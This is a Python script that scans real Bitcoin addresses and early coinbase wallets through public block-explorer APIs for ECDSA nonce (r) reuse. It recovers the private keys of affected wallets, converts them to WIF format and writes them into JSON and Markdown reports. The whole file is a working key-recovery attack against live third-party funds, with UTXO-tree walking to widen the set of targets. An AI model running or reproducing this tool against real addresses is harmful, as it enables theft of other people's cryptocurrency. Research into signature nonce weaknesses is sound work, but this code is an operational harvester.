#!/usr/bin/env python3
"""Scan Bitcoin addresses for ECDSA nonce (r) reuse and recover private keys.

Local replacement for Apify ``adaptive_ottoman/reused-r-bitcoin``:
  1. Fetch raw txs per address (MultiEsplora failover)
  2. Extract (r, s, z) from legacy scriptSig and SegWit witness
  3. Group by repeated r; algebraically recover d when z differs

Usage:
  python3 scan_reused_r.py -a 13KiMqUJ7xD6MhUD2k7mKEoZMHDP9HdWwW
  python3 scan_reused_r.py -f output/apify_addresses.txt --max-txs 200
  python3 scan_reused_r.py --deep --wallet-json output/early_50btc_spent_scan.json \\
      -f output/apify_addresses.txt --max-depth 12
"""

from __future__ import annotations

import argparse
import hashlib
import json
import struct
import sys
import time
from collections import defaultdict, deque
from dataclasses import asdict, dataclass
from datetime import datetime, timezone
from pathlib import Path

_ROOT = Path(__file__).resolve().parents[2]
if str(_ROOT) not in sys.path:
    sys.path.insert(0, str(_ROOT))

from kangaroo_solver.secp256k1 import G, N, compress_pubkey, scalar_mul
from research.chain.multi_esplora import MultiEsplora
from research.harvest.harvest_early_coinbase_sigs import (
    SigRecord,
    analyze,
    legacy_sighash,
    normalize_pubkey_from_script,
    output_pubkey,
    parse_der_sig,
    p2pkh,
    pubkey_from_scriptsig,
    recover_key_from_reuse,
    serialize_outpoint,
    serialize_varint,
)
from weak_entropy_wallet import b58check, priv_to_pub_compressed, ripemd160

OUT_JSON = Path("output/reused_r_scan.json")
OUT_MD = Path("output/reused_r_scan.md")

# Known typos in early_50btc_spent_scan.json (double-leading-1).
ADDRESS_TYPO_FIXES: dict[str, str] = {
    "11Cr8h1s1tMamWUp6kumGenmJkBhWzAE9Zh": "1Cr8h1s1tMamWUp6kumGenmJkBhWzAE9Zh",
    "11GJKMJzhcfy7iJjnE4Rk2a4Hzx45N5Y5yP": "1GJKMJzhcfy7iJjnE4Rk2a4Hzx45N5Y5yP",
}


def fix_address(address: str) -> str:
    return ADDRESS_TYPO_FIXES.get(address, address)


def hash256(data: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(data).digest()).digest()


def script_p2pkh(h160: bytes) -> bytes:
    return bytes.fromhex("76a914") + h160 + bytes.fromhex("88ac")


def parse_sig_blob(sig_hex: str) -> tuple[int, int, int] | None:
    """Parse DER signature hex (scriptSig push or witness item)."""
    if not sig_hex:
        return None
    parsed = parse_der_sig(sig_hex)
    if parsed:
        return parsed
    try:
        raw = bytes.fromhex(sig_hex)
    except ValueError:
        return None
    if not raw:
        return None
    sighash = raw[-1] if raw[-1] in (0x01, 0x02, 0x03, 0x81, 0x82, 0x83) else 1
    body = raw[:-1] if raw[-1] in (0x01, 0x02, 0x03, 0x81, 0x82, 0x83) else raw
    if not body or body[0] != 0x30:
        return None
    pos = 2
    if body[1] & 0x80:
        n = body[1] & 0x7F
        pos = 2 + n
    if pos >= len(body) or body[pos] != 0x02:
        return None
    rlen = body[pos + 1]
    r = int.from_bytes(body[pos + 2 : pos + 2 + rlen], "big")
    j = pos + 2 + rlen
    if j >= len(body) or body[j] != 0x02:
        return None
    slen = body[j + 1]
    s = int.from_bytes(body[j + 2 : j + 2 + slen], "big")
    return r, s, sighash


def bip143_sighash(
    tx: dict,
    vin_index: int,
    script_code_hex: str,
    amount_sats: int,
    sighash_type: int = 1,
) -> int:
    """BIP143 SIGHASH_ALL for P2WPKH / P2SH-P2WPKH."""
    version = struct.pack("<I", tx.get("version", 1))
    prevouts = b"".join(
        serialize_outpoint(v["txid"], v["vout"]) for v in tx["vin"]
    )
    sequences = b"".join(struct.pack("<I", v.get("sequence", 0xFFFFFFFF)) for v in tx["vin"])
    vin = tx["vin"][vin_index]
    outpoint = serialize_outpoint(vin["txid"], vin["vout"])
    script_code = bytes.fromhex(script_code_hex)
    outputs = b""
    for vo in tx["vout"]:
        spk = vo.get("scriptpubkey") or ""
        outputs += struct.pack("<Q", vo["value"]) + serialize_varint(len(bytes.fromhex(spk))) + bytes.fromhex(spk)
    locktime = struct.pack("<I", tx.get("locktime", 0))
    preimage = b"".join(
        [
            version,
            hash256(prevouts),
            hash256(sequences),
            outpoint,
            serialize_varint(len(script_code)) + script_code,
            struct.pack("<Q", amount_sats),
            struct.pack("<I", vin.get("sequence", 0xFFFFFFFF)),
            hash256(outputs),
            locktime,
            struct.pack("<I", sighash_type),
        ]
    )
    return int.from_bytes(hash256(preimage), "big")


def priv_to_wif(d: int, *, compressed: bool = True) -> str:
    payload = d.to_bytes(32, "big")
    if compressed:
        return b58check(0x80, payload + b"\x01")
    return b58check(0x80, payload)


def verify_recovered_key(d: int, pubkey_hex: str) -> bool:
    try:
        px, py = scalar_mul(d, G)
        x = format(px, "064x")
        prefix = "02" if py % 2 == 0 else "03"
        return (prefix + x).lower() == pubkey_hex.lower()
    except Exception:
        return False


def addresses_from_file(path: Path) -> list[str]:
    lines = path.read_text().splitlines()
    out: list[str] = []
    for line in lines:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        out.append(line.split()[0])
    return out


@dataclass
class AddressScanResult:
    address: str
    tx_count: int = 0
    signatures: int = 0
    nonce_reuse_groups: int = 0
    recovered_keys: int = 0
    error: str | None = None


def address_from_vin(vin: dict) -> str | None:
    """Resolve spending address from prevout script or scriptsig pubkey."""
    prevout = vin.get("prevout") or {}
    addr = prevout.get("scriptpubkey_address")
    if addr:
        return addr
    spk = prevout.get("scriptpubkey") or ""
    pub = output_pubkey(spk)
    if pub:
        return p2pkh(pub)
    ss = vin.get("scriptsig") or ""
    pub = pubkey_from_scriptsig(ss)
    if pub:
        return p2pkh(pub)
    return None


def vin_spends_address(vin: dict, address: str) -> bool:
    return address_from_vin(vin) == fix_address(address)


def vin_spends_pubkey(
    api: MultiEsplora,
    vin: dict,
    *,
    pubkey: str,
    address: str,
    coinbase_txid: str,
    prev_cache: dict[str, dict],
) -> bool:
    """True when prevout is locked to this wallet pubkey (P2PK or P2PKH)."""
    addr = fix_address(address)
    try:
        prevout = vin.get("prevout")
        if prevout:
            spk = prevout.get("scriptpubkey") or ""
            out_pub = output_pubkey(spk)
            if out_pub and out_pub.lower() == pubkey.lower():
                return True
            if prevout.get("scriptpubkey_address") == addr:
                return True
        else:
            ptx = api.tx(vin["txid"], prev_cache)
            pvo = ptx["vout"][vin["vout"]]
            spk = pvo.get("scriptpubkey") or ""
            out_pub = output_pubkey(spk)
            if out_pub and out_pub.lower() == pubkey.lower():
                return True
            if pvo.get("scriptpubkey_address") == addr:
                return True
        if coinbase_txid and vin["txid"] == coinbase_txid and vin["vout"] == 0:
            return True
    except Exception:
        return False
    return False


def harvest_tx_for_address(
    api: MultiEsplora,
    txid: str,
    address: str,
    *,
    pubkey: str | None = None,
    coinbase_txid: str = "",
    mined_block: int = 0,
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
) -> list[SigRecord]:
    tx = api.tx(txid, tx_cache)
    records: list[SigRecord] = []

    for vi, vin in enumerate(tx.get("vin", [])):
        if vin.get("is_coinbase"):
            continue
        if pubkey:
            if not vin_spends_pubkey(
                api,
                vin,
                pubkey=pubkey,
                address=address,
                coinbase_txid=coinbase_txid,
                prev_cache=prev_cache,
            ):
                continue
        elif address and not vin_spends_address(vin, address):
            continue
        sk = (txid, vi)
        if sk in seen:
            continue

        r: int | None = None
        s: int | None = None
        stype = 1
        pub: str | None = None
        source = ""

        ss = vin.get("scriptsig") or ""
        parsed = parse_sig_blob(ss)
        if parsed:
            r, s, stype = parsed
            pub = pubkey_from_scriptsig(ss)
            source = "scriptsig"

        witness = vin.get("witness") or []
        if r is None and witness:
            parsed = parse_sig_blob(witness[0])
            if parsed:
                r, s, stype = parsed
                source = "witness[0]"
                if len(witness) > 1 and witness[1]:
                    pub = witness[1]
                    if pub.startswith("04") and len(pub) == 130:
                        x = pub[2:66]
                        y = int(pub[66:130], 16)
                        pub = ("02" if y % 2 == 0 else "03") + x

        if r is None or s is None:
            continue

        try:
            prevout = vin.get("prevout") or {}
            if prevout:
                spk = prevout.get("scriptpubkey") or ""
                amount = prevout.get("value", 0)
            else:
                ptx = api.tx(vin["txid"], prev_cache)
                pvo = ptx["vout"][vin["vout"]]
                spk = pvo.get("scriptpubkey") or ""
                amount = pvo["value"]
            if not pub:
                pub = output_pubkey(spk)
            if witness and source.startswith("witness"):
                if pub:
                    h160 = ripemd160(hashlib.sha256(bytes.fromhex(pub)).digest())
                    script_code = script_p2pkh(h160).hex()
                    z = bip143_sighash(tx, vi, script_code, amount, stype)
                else:
                    z = 0
            else:
                z = legacy_sighash(tx, vi, spk, stype)
        except Exception:
            z = 0

        if not pub:
            continue

        rec_addr = fix_address(address) if address else p2pkh(pub)
        seen.add(sk)
        records.append(
            SigRecord(
                mined_block=mined_block,
                pubkey=pub,
                address=rec_addr,
                txid=txid,
                vin=vi,
                block_height=tx.get("status", {}).get("block_height"),
                r=hex(r),
                s=hex(s),
                z=hex(z) if z else "0x0",
                sighash_type=stype,
                prev_txid=vin["txid"],
                prev_vout=vin["vout"],
            )
        )
    return records


def harvest_tx_all_vins_unfiltered(
    api: MultiEsplora,
    txid: str,
    *,
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
) -> list[SigRecord]:
    """Harvest every vin signature in a tx (no address filter)."""
    return harvest_tx_for_address(
        api,
        txid,
        "",
        tx_cache=tx_cache,
        prev_cache=prev_cache,
        seen=seen,
    )


def walk_utxo_tree(
    api: MultiEsplora,
    *,
    seed_utxos: list[str],
    pubkey: str | None,
    address: str,
    coinbase_txid: str,
    mined_block: int,
    max_depth: int,
    max_nodes: int,
    nodes_budget: list[int] | None,
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
    txids_done: set[str],
) -> list[SigRecord]:
    """BFS outspend walk from seed outpoints (``txid:vout`` keys)."""
    records: list[SigRecord] = []
    queue: deque[tuple[str, int]] = deque((u, 0) for u in seed_utxos)
    seen_utxo: set[str] = set()
    nodes = 0

    while queue and nodes < max_nodes:
        if nodes_budget is not None and nodes_budget[0] <= 0:
            break
        utxo_key, depth = queue.popleft()
        if utxo_key in seen_utxo:
            continue
        seen_utxo.add(utxo_key)
        ptxid, pvout_s = utxo_key.split(":")
        pvout = int(pvout_s)
        try:
            osp = api.get_json(f"/tx/{ptxid}/outspend/{pvout}", key=f"outspend:{ptxid}:{pvout}")
        except Exception:
            continue
        if not osp.get("spent"):
            continue
        spend_txid = osp["txid"]
        nodes += 1
        if nodes_budget is not None:
            nodes_budget[0] -= 1
        if spend_txid not in txids_done:
            txids_done.add(spend_txid)
            records.extend(
                harvest_tx_for_address(
                    api,
                    spend_txid,
                    address,
                    pubkey=pubkey,
                    coinbase_txid=coinbase_txid,
                    mined_block=mined_block,
                    tx_cache=tx_cache,
                    prev_cache=prev_cache,
                    seen=seen,
                )
            )
        if depth >= max_depth:
            continue
        try:
            tx = api.tx(spend_txid, tx_cache)
            for i in range(len(tx.get("vout", []))):
                queue.append((f"{spend_txid}:{i}", depth + 1))
        except Exception:
            continue
    return records


def harvest_wallet_entry(
    api: MultiEsplora,
    entry: dict,
    *,
    max_txs: int,
    max_depth: int,
    max_nodes: int,
    nodes_budget: list[int] | None,
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
) -> list[SigRecord]:
    """Pubkey-aware harvest: spent_txid, address history, and coinbase UTXO tree."""
    pub = entry.get("pubkey_compressed") or ""
    if not pub and entry.get("coinbase_txid"):
        try:
            tx = api.tx(entry["coinbase_txid"], tx_cache)
            pub = normalize_pubkey_from_script(tx["vout"][0].get("scriptpubkey", "")) or ""
        except Exception:
            pub = ""
    if not pub:
        return []

    addr = fix_address(entry.get("p2pkh_address") or p2pkh(pub))
    mined = int(entry.get("block", 0))
    coinbase_txid = entry.get("coinbase_txid", "")
    records: list[SigRecord] = []
    txids_done: set[str] = set()

    def harvest_txid(txid: str) -> None:
        if not txid or txid in txids_done:
            return
        txids_done.add(txid)
        records.extend(
            harvest_tx_for_address(
                api,
                txid,
                addr,
                pubkey=pub,
                coinbase_txid=coinbase_txid,
                mined_block=mined,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
            )
        )

    if entry.get("spent_txid"):
        harvest_txid(entry["spent_txid"])
    try:
        for tx_summary in api.address_txs(addr, max_txs=max_txs):
            harvest_txid(tx_summary["txid"])
    except Exception:
        pass

    if coinbase_txid:
        records.extend(
            walk_utxo_tree(
                api,
                seed_utxos=[f"{coinbase_txid}:0"],
                pubkey=pub,
                address=addr,
                coinbase_txid=coinbase_txid,
                mined_block=mined,
                max_depth=max_depth,
                max_nodes=max_nodes,
                nodes_budget=nodes_budget,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
                txids_done=txids_done,
            )
        )
    return records


def load_harvest_txids_by_address(path: Path) -> dict[str, list[str]]:
    if not path.exists():
        return {}
    data = json.loads(path.read_text())
    by_addr: dict[str, list[str]] = defaultdict(list)
    for sig in data.get("signatures", []):
        addr = fix_address(sig.get("address") or "")
        txid = sig.get("txid")
        if addr and txid and txid not in by_addr[addr]:
            by_addr[addr].append(txid)
    return dict(by_addr)


def harvest_address_deep(
    api: MultiEsplora,
    address: str,
    *,
    max_txs: int,
    max_depth: int,
    max_nodes: int,
    nodes_budget: list[int] | None,
    seed_txids: list[str],
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
) -> list[SigRecord]:
    """Deep harvest for relay / cluster addresses (no wallet entry)."""
    addr = fix_address(address)
    records: list[SigRecord] = []
    txids_done: set[str] = set()
    seed_utxos: list[str] = []

    def harvest_txid(txid: str) -> None:
        if not txid or txid in txids_done:
            return
        txids_done.add(txid)
        recs = harvest_tx_for_address(
            api,
            txid,
            addr,
            tx_cache=tx_cache,
            prev_cache=prev_cache,
            seen=seen,
        )
        records.extend(recs)
        try:
            tx = api.tx(txid, tx_cache)
            for i in range(len(tx.get("vout", []))):
                seed_utxos.append(f"{txid}:{i}")
        except Exception:
            pass

    for txid in seed_txids:
        harvest_txid(txid)
    try:
        for tx_summary in api.address_txs(addr, max_txs=max_txs):
            harvest_txid(tx_summary["txid"])
    except Exception:
        pass

    records.extend(
        walk_utxo_tree(
            api,
            seed_utxos=seed_utxos,
            pubkey=None,
            address=addr,
            coinbase_txid="",
            mined_block=0,
            max_depth=max_depth,
            max_nodes=max_nodes,
            nodes_budget=nodes_budget,
            tx_cache=tx_cache,
            prev_cache=prev_cache,
            seen=seen,
            txids_done=txids_done,
        )
    )
    return records


def scan_address(
    api: MultiEsplora,
    address: str,
    *,
    max_txs: int,
    extra_txids: list[str] | None = None,
    tx_cache: dict[str, dict],
    prev_cache: dict[str, dict],
    seen: set[tuple[str, int]],
) -> tuple[list[SigRecord], AddressScanResult]:
    meta = AddressScanResult(address=address)
    records: list[SigRecord] = []
    txids_seen: set[str] = set()
    try:
        info = api.get_json(f"/address/{address}", key=f"addr:{address}")
        meta.tx_count = (info.get("chain_stats") or {}).get("tx_count", 0)
        txs = api.address_txs(address, max_txs=max_txs)
        for tx_summary in txs:
            txids_seen.add(tx_summary["txid"])
            recs = harvest_tx_for_address(
                api,
                tx_summary["txid"],
                address,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
            )
            records.extend(recs)
        for txid in extra_txids or []:
            if txid in txids_seen:
                continue
            recs = harvest_tx_for_address(
                api,
                txid,
                address,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
            )
            records.extend(recs)
    except Exception as exc:
        meta.error = str(exc)
    meta.signatures = len(records)
    return records, meta


def enrich_recovered_keys(analysis: dict) -> list[dict]:
    enriched: list[dict] = []
    for rec in analysis.get("recovered_keys", []):
        d = int(rec["d_hex"], 16)
        verified = verify_recovered_key(d, rec["pubkey"])
        priv_bytes = d.to_bytes(32, "big")
        entry = {
            **rec,
            "verified": verified,
            "wif_compressed": priv_to_wif(d, compressed=True),
            "p2pkh": p2pkh(rec["pubkey"]),
            "p2pkh_from_key": b58check(0x00, ripemd160(hashlib.sha256(priv_to_pub_compressed(priv_bytes)).digest())),
        }
        enriched.append(entry)
    return enriched


def write_markdown(
    path: Path,
    *,
    addresses: list[str],
    per_address: list[AddressScanResult],
    analysis: dict,
    enriched_keys: list[dict],
    api_stats: dict,
) -> None:
    lines = [
        "# ECDSA nonce (r) reuse scan",
        "",
        f"Generated: {datetime.now(timezone.utc).isoformat()}",
        "",
        "## Summary",
        "",
        f"| Addresses scanned | {len(addresses)} |",
        f"| Total signatures | {analysis.get('total_signatures', 0)} |",
        f"| Unique r values | {analysis.get('unique_r', 0)} |",
        f"| Nonce reuse groups | {len(analysis.get('nonce_reuse', []))} |",
        f"| Recovered keys | {len(enriched_keys)} |",
        "",
        "## Per address",
        "",
        "| Address | Txs (chain) | Sigs | Reuse groups | Error |",
        "|---------|-------------|------|--------------|-------|",
    ]
    reuse_by_addr: dict[str, int] = defaultdict(int)
    for group in analysis.get("nonce_reuse", []):
        for txid in group.get("txids", []):
            pass  # counted globally below
    for m in per_address:
        lines.append(
            f"| `{m.address}` | {m.tx_count} | {m.signatures} | — | {m.error or ''} |"
        )

    if analysis.get("nonce_reuse"):
        lines.extend(["", "## Nonce reuse groups", ""])
        for i, group in enumerate(analysis["nonce_reuse"], 1):
            lines.append(f"### Group {i}: r=`{group['r']}`")
            lines.append(f"- Signatures: {group['count']}")
            lines.append(f"- Pubkeys: {', '.join(f'`{p}`' for p in group['pubkeys'])}")
            lines.append(f"- Cross-wallet: {group.get('cross_wallet')}")
            lines.append(f"- Txids: {', '.join(f'`{t}`' for t in group['txids'])}")
            lines.append("")

    if enriched_keys:
        lines.extend(["", "## Recovered private keys", ""])
        for rec in enriched_keys:
            lines.append(f"- Pubkey `{rec['pubkey']}`")
            lines.append(f"  - verified: **{rec['verified']}**")
            lines.append(f"  - d: `{rec['d_hex']}`")
            lines.append(f"  - WIF: `{rec['wif_compressed']}`")
            lines.append(f"  - P2PKH: `{rec['p2pkh_from_key']}`")
            lines.append("")

    lines.extend(["", "## API mirror stats", "", "```json", json.dumps(api_stats, indent=2), "```"])
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("\n".join(lines) + "\n")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("-a", "--address", action="append", default=[], help="Bitcoin address (repeatable)")
    ap.add_argument("-f", "--addresses-file", type=Path, help="Newline-separated address list")
    ap.add_argument("-t", "--txid", action="append", default=[], help="Explicit txid to scan (with -a for spend filter)")
    ap.add_argument("--wallet-json", type=Path, help="early_50btc_spent_scan.json — wallet entries for deep harvest")
    ap.add_argument(
        "--harvest-json",
        type=Path,
        help="early_coinbase_sig_harvest.json — seed txids for relay/cluster addresses",
    )
    ap.add_argument("--deep", action="store_true", help="Walk UTXO outspend trees (pubkey + relay addresses)")
    ap.add_argument("--max-depth", type=int, default=12, help="Outspend BFS depth (default 12)")
    ap.add_argument("--max-nodes", type=int, default=1500, help="Max outspend API calls (default 1500)")
    ap.add_argument("--max-txs", type=int, default=100, help="Max txs per address (default 100)")
    ap.add_argument("-o", "--output", type=Path, default=OUT_JSON)
    ap.add_argument("--md", type=Path, default=OUT_MD, help="Markdown report path")
    ap.add_argument("--no-recover", action="store_true", help="Skip key recovery (grouping only)")
    args = ap.parse_args()

    addresses: list[str] = list(args.address)
    if args.addresses_file:
        addresses.extend(addresses_from_file(args.addresses_file))
    addresses = list(dict.fromkeys(addresses))
    if not addresses and not args.txid and not (args.deep and args.wallet_json):
        ap.error("provide addresses (-a/-f), txids (-t), or --deep --wallet-json")

    wallet_txids: dict[str, list[str]] = defaultdict(list)
    wallets: list[dict] = []
    if args.wallet_json and args.wallet_json.exists():
        scan_data = json.loads(args.wallet_json.read_text())
        wallets = list(scan_data.get("spent_enriched", scan_data.get("spent", [])))
        for w in wallets:
            addr = fix_address(w.get("p2pkh_address") or "")
            if w.get("spent_txid") and addr:
                wallet_txids[addr].append(w["spent_txid"])

    harvest_txids = load_harvest_txids_by_address(args.harvest_json) if args.harvest_json else {}
    if not harvest_txids:
        default_harvest = Path("output/early_coinbase_sig_harvest.json")
        if default_harvest.exists():
            harvest_txids = load_harvest_txids_by_address(default_harvest)

    api = MultiEsplora()
    tx_cache: dict[str, dict] = {}
    prev_cache: dict[str, dict] = {}
    seen: set[tuple[str, int]] = set()
    all_records: list[SigRecord] = []
    per_address: list[AddressScanResult] = []

    wallet_addrs = {fix_address(w.get("p2pkh_address") or "") for w in wallets if w.get("p2pkh_address")}
    nodes_budget = [args.max_nodes] if args.deep else None

    if args.deep and wallets:
        print(f"Deep harvest: {len(wallets)} wallets (depth={args.max_depth}, nodes={args.max_nodes})", flush=True)
        for i, w in enumerate(wallets, 1):
            addr = fix_address(w.get("p2pkh_address") or "")
            print(f"[wallet {i}/{len(wallets)}] block {w.get('block')} {addr[:20]}…", flush=True)
            try:
                recs = harvest_wallet_entry(
                    api,
                    w,
                    max_txs=args.max_txs,
                    max_depth=args.max_depth,
                    max_nodes=args.max_nodes,
                    nodes_budget=nodes_budget,
                    tx_cache=tx_cache,
                    prev_cache=prev_cache,
                    seen=seen,
                )
                partial = analyze(recs)
                per_address.append(
                    AddressScanResult(
                        address=addr,
                        signatures=len(recs),
                        nonce_reuse_groups=len(partial.get("nonce_reuse", [])),
                        recovered_keys=len(partial.get("recovered_keys", [])),
                    )
                )
                all_records.extend(recs)
                print(f"  -> {len(recs)} sigs", flush=True)
            except Exception as exc:
                per_address.append(AddressScanResult(address=addr, error=str(exc)))
                print(f"  -> ERROR: {exc}", flush=True)
            time.sleep(0.04)

    extra_addresses = list(dict.fromkeys(fix_address(a) for a in addresses))

    scan_targets: list[tuple[str, list[str]]] = []
    if extra_addresses:
        for addr in extra_addresses:
            extra = list(args.txid) + wallet_txids.get(addr, []) + harvest_txids.get(addr, [])
            scan_targets.append((addr, extra))
    elif not args.deep and addresses:
        for addr in addresses:
            extra = list(args.txid) + wallet_txids.get(fix_address(addr), [])
            scan_targets.append((fix_address(addr), extra))
    elif args.txid:
        scan_targets.append(("", list(args.txid)))

    for i, (addr, extra_txids) in enumerate(scan_targets, 1):
        if args.deep and addr in wallet_addrs and wallets:
            continue  # already harvested via wallet entry
        label = addr or "(txid-only)"
        print(f"[addr {i}/{len(scan_targets)}] scan {label} (max {args.max_txs} txs)", flush=True)
        if addr and args.deep:
            recs = harvest_address_deep(
                api,
                addr,
                max_txs=args.max_txs,
                max_depth=args.max_depth,
                max_nodes=args.max_nodes,
                nodes_budget=nodes_budget,
                seed_txids=extra_txids,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
            )
            meta = AddressScanResult(address=addr, signatures=len(recs))
        elif addr:
            recs, meta = scan_address(
                api,
                addr,
                max_txs=args.max_txs,
                extra_txids=extra_txids,
                tx_cache=tx_cache,
                prev_cache=prev_cache,
                seen=seen,
            )
        else:
            meta = AddressScanResult(address="")
            recs = []
            for txid in extra_txids:
                recs.extend(
                    harvest_tx_all_vins_unfiltered(
                        api, txid, tx_cache=tx_cache, prev_cache=prev_cache, seen=seen
                    )
                )
            meta.signatures = len(recs)
        all_records.extend(recs)
        analysis_partial = analyze(recs)
        meta.nonce_reuse_groups = len(analysis_partial.get("nonce_reuse", []))
        meta.recovered_keys = len(analysis_partial.get("recovered_keys", []))
        per_address.append(meta)
        print(
            f"  -> {meta.signatures} sigs, {meta.tx_count} chain txs"
            + (f" ERROR: {meta.error}" if meta.error else ""),
            flush=True,
        )
        time.sleep(0.05)

    analysis = analyze(all_records)
    enriched_keys: list[dict] = []
    if not args.no_recover:
        enriched_keys = enrich_recovered_keys(analysis)

    out = {
        "generated_at": datetime.now(timezone.utc).isoformat(),
        "config": {
            "addresses": addresses,
            "max_txs_per_address": args.max_txs,
            "wallet_json": str(args.wallet_json) if args.wallet_json else None,
            "harvest_json": str(args.harvest_json) if args.harvest_json else None,
            "deep": args.deep,
            "max_depth": args.max_depth if args.deep else None,
            "max_nodes": args.max_nodes if args.deep else None,
            "extra_txids": args.txid,
        },
        "summary": {
            "addresses_scanned": len(per_address) or len(addresses),
            "wallets_deep_harvested": len(wallets) if args.deep and wallets else 0,
            "total_signatures": len(all_records),
            "unique_pubkeys": analysis.get("unique_pubkeys", 0),
            "unique_r": analysis.get("unique_r", 0),
            "nonce_reuse_groups": len(analysis.get("nonce_reuse", [])),
            "cross_wallet_reuse": sum(1 for g in analysis.get("nonce_reuse", []) if g.get("cross_wallet")),
            "recovered_keys": len(enriched_keys),
            "verified_keys": sum(1 for k in enriched_keys if k.get("verified")),
        },
        "per_address": [asdict(m) for m in per_address],
        "analysis": analysis,
        "recovered_keys": enriched_keys,
        "signatures": [asdict(r) for r in all_records],
        "api_stats": api.stats_summary(),
    }

    args.output.parent.mkdir(parents=True, exist_ok=True)
    args.output.write_text(json.dumps(out, indent=2))
    write_markdown(
        args.md,
        addresses=addresses,
        per_address=per_address,
        analysis=analysis,
        enriched_keys=enriched_keys,
        api_stats=out["api_stats"],
    )
    print(json.dumps(out["summary"], indent=2))
    print(f"Wrote {args.output} and {args.md}")


if __name__ == "__main__":
    main()
